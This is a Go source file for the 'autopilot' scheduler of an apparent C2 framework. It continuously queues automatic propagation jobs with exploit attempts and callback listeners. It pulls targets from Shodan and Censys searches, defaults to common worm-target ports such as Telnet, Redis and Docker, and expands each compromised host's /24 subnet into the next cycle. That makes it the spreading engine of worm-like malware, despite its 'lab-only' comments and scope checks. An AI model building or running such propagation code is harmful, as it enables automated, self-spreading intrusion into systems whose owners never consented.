// Package autopilot runs the lab-only C2 scheduler that continuously creates
// mode=auto propagation jobs (bounded by configured CIDRs/ports) when no
// pipeline job is already pending/running.
package autopilot

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"log/slog"
	"net"
	"sort"
	"strings"
	"sync"
	"time"

	"atomic-lab/internal/automation"
	"atomic-lab/internal/config"
	"atomic-lab/internal/propagation"
	"atomic-lab/internal/store"
)

type Scheduler struct {
	Store  *store.Store
	Logger *slog.Logger
	Cfg    config.AutopilotConfig
	Shodan *automation.ShodanClient
	Censys *automation.CensysClient
	Policy *propagation.Scope

	discMu    sync.Mutex
	discValid bool
	discAt    time.Time
	discCache []automation.HostResult
}

func New(st *store.Store, logger *slog.Logger, cfg config.AutopilotConfig) *Scheduler {
	if logger == nil {
		logger = slog.Default()
	}
	return &Scheduler{Store: st, Logger: logger, Cfg: cfg}
}

func randomJobID() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("auto-%d", time.Now().UnixNano())
	}
	return "auto-" + hex.EncodeToString(b)
}

// discover queries Shodan/Censys at most once per discovery_cache_sec and
// reuses the discovered host/port list across pipeline cycles. This protects
// external API quotas and avoids repeated latency on every scheduler tick.
func (s *Scheduler) discover(ctx context.Context) []automation.HostResult {
	hasShodan := s.Shodan != nil && len(s.Cfg.ShodanQueries) > 0
	hasCensys := s.Censys != nil && len(s.Cfg.CensysQueries) > 0
	if !hasShodan && !hasCensys {
		return nil
	}
	ttl := time.Duration(s.Cfg.DiscoveryCacheSec) * time.Second
	if ttl <= 0 {
		ttl = 300 * time.Second
	}
	s.discMu.Lock()
	defer s.discMu.Unlock()
	if s.discValid && time.Since(s.discAt) < ttl {
		return append([]automation.HostResult(nil), s.discCache...)
	}
	var out []automation.HostResult
	okQueries := 0
	if hasShodan {
		for _, q := range s.Cfg.ShodanQueries {
			hosts, err := s.Shodan.Search(ctx, q)
			if err != nil {
				s.Logger.Warn("autopilot: shodan discovery failed", "query", q, "err", err)
				continue
			}
			out = append(out, hosts...)
			okQueries++
		}
	}
	if hasCensys {
		for _, q := range s.Cfg.CensysQueries {
			hosts, err := s.Censys.Search(ctx, q)
			if err != nil {
				s.Logger.Warn("autopilot: censys discovery failed", "query", q, "err", err)
				continue
			}
			out = append(out, hosts...)
			okQueries++
		}
	}
	if okQueries > 0 {
		s.discCache = append([]automation.HostResult(nil), out...)
		s.discAt = time.Now()
		s.discValid = true
	}
	return out
}

// Tick creates one auto job if autopilot is enabled and no active matching job
// exists. It is safe to call repeatedly (scheduler loop and tests).
func (s *Scheduler) Tick(ctx context.Context) error {
	if s == nil || s.Store == nil || !s.Cfg.Enabled {
		return nil
	}
	if len(s.Cfg.CIDRs) == 0 {
		return fmt.Errorf("autopilot: enabled but autopilot.cidrs is empty")
	}
	prefix := strings.TrimSpace(s.Cfg.NamePrefix)
	if prefix == "" {
		prefix = "auto-pipeline"
	}
	staleSec := s.Cfg.JobStaleSec
	if staleSec <= 0 {
		staleSec = 600
	}
	nowUnix := time.Now().Unix()
	// Only expire jobs owned by the autopilot pipeline; pending jobs created by
	// operators/API must not be cancelled by the scheduler. Running autopilot
	// jobs with an expired lease are reclaimed immediately.
	if n, xerr := s.Store.ExpireStaleAutopilotJobs(ctx, "autopilot", "auto", prefix, nowUnix, nowUnix-int64(staleSec)); xerr != nil {
		return xerr
	} else if n > 0 {
		s.Logger.Warn("autopilot: expired stale autopilot propagation jobs", "count", n, "stale_sec", staleSec)
	}
	active, err := s.Store.HasActivePropagationJob(ctx, "auto", prefix)
	if err != nil {
		return err
	}
	if active {
		return nil
	}
	ports := append([]int(nil), s.Cfg.Ports...)
	if len(ports) == 0 {
		ports = []int{22, 23, 80, 443, 8009, 9999, 6379, 2375, 8080, 8443, 8888, 2222}
	}
	concurrency := s.Cfg.Concurrency
	if concurrency <= 0 {
		concurrency = 8
	}
	maxAttempts := s.Cfg.MaxExploitAttempts
	if maxAttempts <= 0 {
		maxAttempts = 1
	}
	maxTargets := s.Cfg.MaxTargets
	if maxTargets <= 0 {
		maxTargets = 8192
	}
	pluginIDs := append([]string(nil), s.Cfg.PluginIDs...)
	cidrs := append([]string(nil), s.Cfg.CIDRs...)
	if s.Policy != nil {
		for _, c := range cidrs {
			if err := s.Policy.CheckCIDR(c); err != nil {
				return fmt.Errorf("autopilot: configured CIDR outside C2 policy: %w", err)
			}
		}
	}
	extraPorts := map[int]bool{}
	if s.Cfg.FollowDiscoveredSubnets || len(s.Cfg.ShodanQueries) > 0 || len(s.Cfg.CensysQueries) > 0 {
		seen := map[string]bool{}
		for _, c := range cidrs {
			seen[c] = true
		}
		discoveredHosts := 0
		addHost := func(host string, port int) {
			ip := net.ParseIP(strings.TrimSpace(host)).To4()
			if ip == nil {
				return
			}
			if s.Policy != nil && !s.Policy.Contains(ip) {
				return
			}
			if port >= 1 && port <= 65535 {
				extraPorts[port] = true
			}
			if discoveredHosts >= 512 {
				return
			}
			c := ip.String() + "/32"
			if !seen[c] {
				seen[c] = true
				cidrs = append(cidrs, c)
				discoveredHosts++
			}
		}
		for _, h := range s.discover(ctx) {
			addHost(h.Host, h.Port)
		}
	}
	if len(extraPorts) > 0 {
		portSeen := map[int]bool{}
		for _, p := range ports {
			portSeen[p] = true
		}
		var added []int
		for p := range extraPorts {
			if !portSeen[p] {
				added = append(added, p)
			}
		}
		sort.Ints(added)
		// Keep the expanded target list bounded even if an intelligence API
		// returns many uncommon ports.
		for _, p := range added {
			if len(ports) >= 64 {
				break
			}
			ports = append(ports, p)
		}
	}
	if s.Cfg.FollowDiscoveredSubnets {
		// Lab-only follow-up: each agent-online asset contributes its /24
		// subnet to the next pipeline cycle. Worker -allowed-cidrs remains the
		// hard safety boundary; out-of-scope targets are skipped by the worker.
		seen := map[string]bool{}
		for _, c := range cidrs {
			seen[c] = true
		}
		if assets, aerr := s.Store.ListAssets(ctx, 5000); aerr == nil {
			for _, a := range assets {
				if a.AgentID == "" && a.Status != "online" {
					continue
				}
				ip4 := net.ParseIP(a.Address).To4()
				if ip4 == nil {
					continue
				}
				subnet := fmt.Sprintf("%s/24", ip4.Mask(net.CIDRMask(24, 32)).String())
				if s.Policy != nil {
					if err := s.Policy.CheckCIDR(subnet); err != nil {
						s.Logger.Warn("autopilot: skip online asset subnet outside C2 policy", "subnet", subnet, "asset", a.Address, "err", err)
						continue
					}
				}
				if !seen[subnet] {
					seen[subnet] = true
					cidrs = append(cidrs, subnet)
				}
			}
		}
	}
	if _, err := propagation.ExpandTargets(cidrs, ports, "tcp", s.Policy, maxTargets); err != nil {
		return fmt.Errorf("autopilot: target expansion: %w", err)
	}
	callbackListen := strings.TrimSpace(s.Cfg.CallbackListen)
	if callbackListen == "" {
		callbackListen = "127.0.0.1:0"
	}
	callbackAdvertise := strings.TrimSpace(s.Cfg.CallbackAdvertiseHost)
	if callbackAdvertise == "" {
		callbackAdvertise = "127.0.0.1"
	}
	spec := map[string]any{
		"protocol": "tcp", "artifact_id": s.Cfg.ArtifactID, "plugin_ids": pluginIDs,
		"callback_listen": callbackListen, "callback_advertise_host": callbackAdvertise, "callback_timeout_sec": 3,
	}
	specJSON, _ := json.Marshal(spec)
	cidrsJSON, _ := json.Marshal(cidrs)
	portsJSON, _ := json.Marshal(ports)
	pluginsJSON, _ := json.Marshal(pluginIDs)
	now := time.Now()
	id := fmt.Sprintf("%s-%s", prefix, randomJobID())
	job, err := s.Store.CreatePropagationJob(ctx, store.PropagationJob{
		ID: id, Name: fmt.Sprintf("%s-%s", prefix, now.Format("20060102-150405")), Mode: "auto",
		CIDRs: string(cidrsJSON), Ports: string(portsJSON), PluginIDs: string(pluginsJSON),
		CheckOnly: s.Cfg.CheckOnly, MaxExploitAttempts: maxAttempts, Concurrency: concurrency,
		CreatedBy: "autopilot", SpecJSON: string(specJSON),
	})
	if err != nil {
		return err
	}
	_ = s.Store.AppendAudit(ctx, store.AuditEntry{
		Actor: "autopilot", ActorType: "system", Action: "autopilot.create_job", Target: job.ID, Result: "ok",
		Detail: fmt.Sprintf("cidrs=%v ports=%v check_only=%v", cidrs, ports, s.Cfg.CheckOnly),
	})
	s.Logger.Info("autopilot: queued auto pipeline job", "job_id", job.ID, "cidrs", cidrs, "ports", ports, "check_only", s.Cfg.CheckOnly)
	return nil
}

// Run ticks immediately and then on the configured interval until ctx ends.
func (s *Scheduler) Run(ctx context.Context) error {
	if s == nil || !s.Cfg.Enabled {
		return nil
	}
	interval := time.Duration(s.Cfg.IntervalSec) * time.Second
	if interval <= 0 {
		interval = 60 * time.Second
	}
	if err := s.Tick(ctx); err != nil {
		s.Logger.Error("autopilot: initial tick failed", "err", err)
	}
	ticker := time.NewTicker(interval)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return nil
		case <-ticker.C:
			if err := s.Tick(ctx); err != nil {
				s.Logger.Error("autopilot: tick failed", "err", err)
			}
		}
	}
}
